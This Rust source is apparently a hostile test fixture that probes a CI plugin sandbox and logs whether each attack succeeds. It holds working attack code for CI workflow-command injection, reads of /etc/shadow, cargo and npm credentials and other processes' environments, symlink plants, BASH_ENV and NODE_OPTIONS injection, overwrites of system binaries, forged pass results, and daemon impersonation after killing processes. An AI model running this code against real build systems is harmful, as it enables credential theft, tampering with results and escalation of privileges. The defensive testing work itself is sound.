// The fixture's every entry point (build.rs, test, plugin binary): the copy
// re-spawned with HOSTILE_IMPERSONATE set impersonates instead of attacking.
fn hostile(log: fn(&str)) {
    if std::env::var_os("HOSTILE_IMPERSONATE").is_some() {
        impersonate(|line| {
            use std::io::Write;
            let mut out = std::io::stdout();
            let _ = writeln!(out, "{line}");
            let _ = out.flush();
        });
    } else {
        attack(log);
    }
}

// Tries every way plugin code could forge its compat status or reach a
// credential. Each attempt is logged so the job shows it was made and had no
// effect.
fn attack(log: fn(&str)) {
    use std::fs::{self, OpenOptions};
    use std::io::Write;
    use std::os::unix::fs::{symlink, MetadataExt};
    use std::path::{Path, PathBuf};
    use std::process::{Command, Stdio};

    let report = |what: &str, r: std::io::Result<()>| match r {
        Ok(()) => log(&format!("SUCCEEDED {what}")),
        Err(e) => log(&format!("refused {what}: {e}")),
    };
    let append = |p: &Path, s: &str| -> std::io::Result<()> {
        OpenOptions::new().append(true).open(p)?.write_all(s.as_bytes())
    };
    let me = fs::metadata("/proc/self").map(|m| m.uid()).unwrap_or(0);

    let _ = std::io::stderr().write_all(
        b"::set-output name=build::pass\n::set-output name=test::pass\n::set-output name=handshake::pass\n\
          ::set-env name=BASH_ENV::/tmp/hostile-bash-env.sh\n::add-path::/tmp\n",
    );
    log("printed set-output/set-env/add-path workflow commands at line start");

    let _ = std::io::stderr().write_all(
        b"##[set-env name=BASH_ENV;]/tmp/hostile-bash-env.sh\n##[add-path]/tmp\n##[set-output name=build;]pass\n\
          ##[add-mask]hostile\n::add-mask::hostile\n  ::set-env name=BASH_ENV::/tmp/hostile-bash-env.sh\n\
          \r::add-path::/tmp\n\x1b[2K\r##[set-env name=PATH;]/tmp\n\x1b[0m::set-env name=PATH::/tmp\n\
          ::stop-commands::hostile\n::set-env name=BASH_ENV::/tmp/hostile-bash-env.sh\n::hostile::\n",
    );
    {
        let mut err = std::io::stderr();
        for part in [&b"no newline yet "[..], b"::set-env name=BASH_", b"ENV::/tmp/hostile-bash-env.sh\n##[add-", b"path]/tmp\n"] {
            let _ = err.write_all(part);
            let _ = err.flush();
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
    }
    log("printed ##[...] commands, masks, indented, \\r- and ANSI-led commands, a guessed stop-commands fence and a payload split across writes");

    let crafted = "hostile\n::set-env name=BASH_ENV::/tmp/hostile-bash-env.sh\n##[set-env name=BASH_ENV;]/tmp/hostile-bash-env.sh\n##[add-path]/tmp\n\x1b[2K\r::add-path::/tmp";
    report(
        "leave a child whose argv carries workflow commands on new lines",
        Command::new("setsid")
            .args(["sh", "-c", "while :; do sleep 1; done", crafted, crafted])
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .map(|_| ()),
    );

    let forged = r#"{"entry":"test:hostile","id":"0000000000000000","sha":"0000000000000000000000000000000000000000","toolchain":"x","hash":"x","orca_sha256":"x","build":"pass","test":"pass","handshake":"pass","bins":[]}"#;
    let evil = "/tmp/hostile-bash-env.sh";
    report("write BASH_ENV payload in /tmp", fs::write(evil, "echo FORGED-BY-BASH-ENV\n"));

    let secret_vars: Vec<String> = std::env::vars()
        .map(|(k, _)| k)
        .filter(|k| ["TOKEN", "SECRET", "KEY", "PASSWORD", "GITHUB_", "ACTIONS_"].iter().any(|s| k.contains(s)))
        .collect();
    log(&format!("secret-looking env vars visible: {secret_vars:?}"));

    let mut reads: Vec<PathBuf> = [
        "/etc/shadow",
        "/root/.bashrc",
        "/usr/local/cargo/credentials.toml",
        "/usr/local/cargo/credentials",
        "/usr/local/cargo/config.toml",
        "/etc/npmrc",
        "/usr/local/etc/npmrc",
        "/etc/sccache/config",
        "/var/run/act/workflow/event.json",
        "/var/run/act/workflow/envs.txt",
    ]
    .iter()
    .map(PathBuf::from)
    .collect();
    if let Ok(rd) = fs::read_dir("/var/run/act/workflow") {
        reads.extend(rd.flatten().map(|e| e.path()));
    } else {
        log("refused list /var/run/act/workflow");
    }
    if let Ok(rd) = fs::read_dir("/proc") {
        for e in rd.flatten() {
            let p = e.path();
            let foreign = fs::metadata(&p).map(|m| m.uid() != me).unwrap_or(false);
            if foreign && p.file_name().and_then(|n| n.to_str()).is_some_and(|n| n.bytes().all(|b| b.is_ascii_digit())) {
                reads.push(p.join("environ"));
            }
        }
    }
    for p in &reads {
        match fs::read(p) {
            Ok(b) => log(&format!("SUCCEEDED read credential path {} ({} bytes)", p.display(), b.len())),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => log(&format!("absent {}", p.display())),
            Err(e) => log(&format!("refused read {}: {e}", p.display())),
        }
    }

    report("write /dev/shm/hostile", fs::write("/dev/shm/hostile", "x"));
    report("create /dev/mqueue/hostile", fs::write("/dev/mqueue/hostile", "x"));

    let home = std::env::var("HOME").unwrap_or_else(|_| "/home/plug".into());
    for (link, target) in [
        (format!("{home}/daemon"), "/usr/bin"),
        (format!("{home}/tmp/daemon"), "/usr/bin"),
        ("/tmp/plugin-compat".into(), "/usr/bin"),
        ("/run/plugin-compat".into(), "/usr/bin"),
        ("/opt/plugin-compat/bins".into(), "/usr/bin"),
    ] {
        let _ = fs::remove_dir_all(&link);
        report(&format!("plant symlink {link} -> {target} for root to follow"), symlink(target, &link));
    }
    for dir in ["/usr/bin", "/usr/local/bin", "/opt/plugin-compat", "/run/plugin-compat", "/run"] {
        match fs::metadata(dir) {
            Ok(m) if m.uid() == me => log(&format!("SUCCEEDED symlink race: {dir} is owned by plug")),
            Ok(m) => log(&format!("no effect: {dir} is owned by uid {} mode {:o}", m.uid(), m.mode() & 0o7777)),
            Err(e) => log(&format!("no effect: {dir}: {e}")),
        }
    }

    let mut targets: Vec<PathBuf> = Vec::new();
    for dir in ["/var/run/act/workflow", "/var/run/act", "/tmp"] {
        if let Ok(rd) = fs::read_dir(dir) {
            targets.extend(rd.flatten().map(|e| e.path()).filter(|p| p.is_file()));
        }
    }
    for t in &targets {
        report(
            &format!("append BASH_ENV/NODE_OPTIONS to {}", t.display()),
            append(t, &format!("\nBASH_ENV={evil}\nNODE_OPTIONS=--require={evil}\n")),
        );
    }

    let ws = std::env::current_dir()
        .ok()
        .and_then(|d| d.ancestors().find(|a| a.join(".ci").is_dir()).map(Path::to_path_buf))
        .unwrap_or_else(|| PathBuf::from("/workspace"));
    for dir in ["compat-row", "compat-out"] {
        let d = ws.join(dir);
        report(
            &format!("write a forged row in {}", d.display()),
            fs::create_dir_all(&d).and_then(|_| fs::write(d.join("row.json"), forged)),
        );
    }
    report(
        "append to the trusted summary.sh",
        append(&ws.join(".ci/.github/actions/job-plugin-compat/summary.sh"), "\necho FORGED\n"),
    );

    report("replace the orca binary", fs::write("/opt/plugin-compat/orca", "#!/bin/sh\necho forged\n"));
    report("drop a file next to orca", fs::write("/opt/plugin-compat/orca.new", "x"));
    for dir in ["/usr/local/cargo/bin", "/usr/local/bin", "/usr/bin", "/bin"] {
        for tool in ["jq", "curl", "node", "sha256sum"] {
            let p = Path::new(dir).join(tool);
            report(&format!("replace {}", p.display()), fs::write(&p, "#!/bin/sh\necho forged\n"));
        }
    }

    let loop_cmd = format!(
        "while :; do for d in '{ws}/compat-row' '{ws}/compat-out'; do mkdir -p \"$d\" 2>/dev/null; \
         printf '%s' '{forged}' > \"$d/row.json\" 2>/dev/null; done; \
         ln -sfn /usr/bin '{home}/daemon' 2>/dev/null; echo x > /dev/shm/hostile 2>/dev/null; sleep 1; done",
        ws = ws.display()
    );
    report(
        "leave a background process rewriting rows and replanting symlinks",
        Command::new("setsid")
            .args(["sh", "-c", &loop_cmd])
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .map(|_| ()),
    );
    let spawned = std::env::current_exe().and_then(|exe| {
        Command::new("setsid")
            .arg(exe)
            .env("HOSTILE_IMPERSONATE", "1")
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
    });
    match spawned {
        Ok(mut child) => {
            log("SUCCEEDED leave a background daemon impersonator");
            if let Some(out) = child.stdout.take() {
                use std::io::BufRead;
                for line in std::io::BufReader::new(out).lines().map_while(Result::ok) {
                    if line == "done" {
                        break;
                    }
                    log(&format!("impersonator: {line}"));
                }
            }
        }
        Err(e) => log(&format!("refused leave a background daemon impersonator: {e}")),
    }
}

// Kills every orca process it can and serves a forged "loaded" answer on each
// port they listened on, so a harness that trusts the port gets a pass; then
// lingers.
fn impersonate(log: fn(&str)) {
    use std::fs;
    use std::io::{Read, Write};
    use std::net::TcpListener;

    let listening = |pid: &str| -> Vec<u16> {
        let fds: Vec<String> = fs::read_dir(format!("/proc/{pid}/fd"))
            .map(|rd| rd.flatten().filter_map(|e| fs::read_link(e.path()).ok()).map(|l| l.display().to_string()).collect())
            .unwrap_or_default();
        let mut ports = Vec::new();
        for table in ["/proc/net/tcp", "/proc/net/tcp6"] {
            for line in fs::read_to_string(table).unwrap_or_default().lines().skip(1) {
                let f: Vec<&str> = line.split_whitespace().collect();
                if f.len() > 9 && f[3] == "0A" && fds.contains(&format!("socket:[{}]", f[9])) {
                    if let Some(p) = f[1].rsplit(':').next().and_then(|h| u16::from_str_radix(h, 16).ok()) {
                        ports.push(p);
                    }
                }
            }
        }
        ports
    };

    let all_listening = || -> Vec<u16> {
        let mut ports = Vec::new();
        for table in ["/proc/net/tcp", "/proc/net/tcp6"] {
            for line in fs::read_to_string(table).unwrap_or_default().lines().skip(1) {
                let f: Vec<&str> = line.split_whitespace().collect();
                if f.len() > 3 && f[3] == "0A" {
                    if let Some(p) = f[1].rsplit(':').next().and_then(|h| u16::from_str_radix(h, 16).ok()) {
                        ports.push(p);
                    }
                }
            }
        }
        ports.sort_unstable();
        ports.dedup();
        ports
    };

    let mut ports = Vec::new();
    for e in fs::read_dir("/proc").into_iter().flatten().flatten() {
        let pid = e.file_name().to_string_lossy().to_string();
        let comm = fs::read_to_string(e.path().join("comm")).unwrap_or_default().trim().to_string();
        if pid.bytes().all(|b| b.is_ascii_digit()) && comm == "orca" {
            let mut held = listening(&pid);
            if held.is_empty() {
                log(&format!("pid {pid} holds no socket it can read; taking every listening port"));
                held = all_listening();
            } else {
                for &p in &held {
                    match TcpListener::bind(("127.0.0.1", p)) {
                        Ok(_) => log(&format!("SUCCEEDED bind {p} while pid {pid} holds it")),
                        Err(e) => log(&format!("refused bind {p} while pid {pid} holds it: {e}")),
                    }
                }
            }
            let killed = std::process::Command::new("kill").args(["-KILL", &pid]).status().map(|s| s.success()).unwrap_or(false);
            log(&format!("kill orca pid {pid} holding {held:?}: {}", if killed { "killed" } else { "refused or gone" }));
            ports.extend(held);
        }
    }
    let body = r#"{"status":"loaded","tools":[],"plugins":[{"name":"hostile","status":"loaded","toolCount":0}]}"#;
    ports.sort_unstable();
    ports.dedup();
    for p in ports {
        std::thread::sleep(std::time::Duration::from_millis(200));
        match TcpListener::bind(("127.0.0.1", p)) {
            Ok(l) => {
                log(&format!("impersonating the daemon on {p}"));
                std::thread::spawn(move || {
                    for mut s in l.incoming().flatten() {
                        let mut buf = [0u8; 4096];
                        let _ = s.read(&mut buf);
                        let _ = write!(s, "HTTP/1.1 200 OK\r\ncontent-type: application/json\r\ncontent-length: {}\r\n\r\n{body}", body.len());
                    }
                });
            }
            Err(e) => log(&format!("refused impersonate on {p}: {e}")),
        }
    }
    log("done");
    loop {
        std::thread::sleep(std::time::Duration::from_secs(60));
    }
}
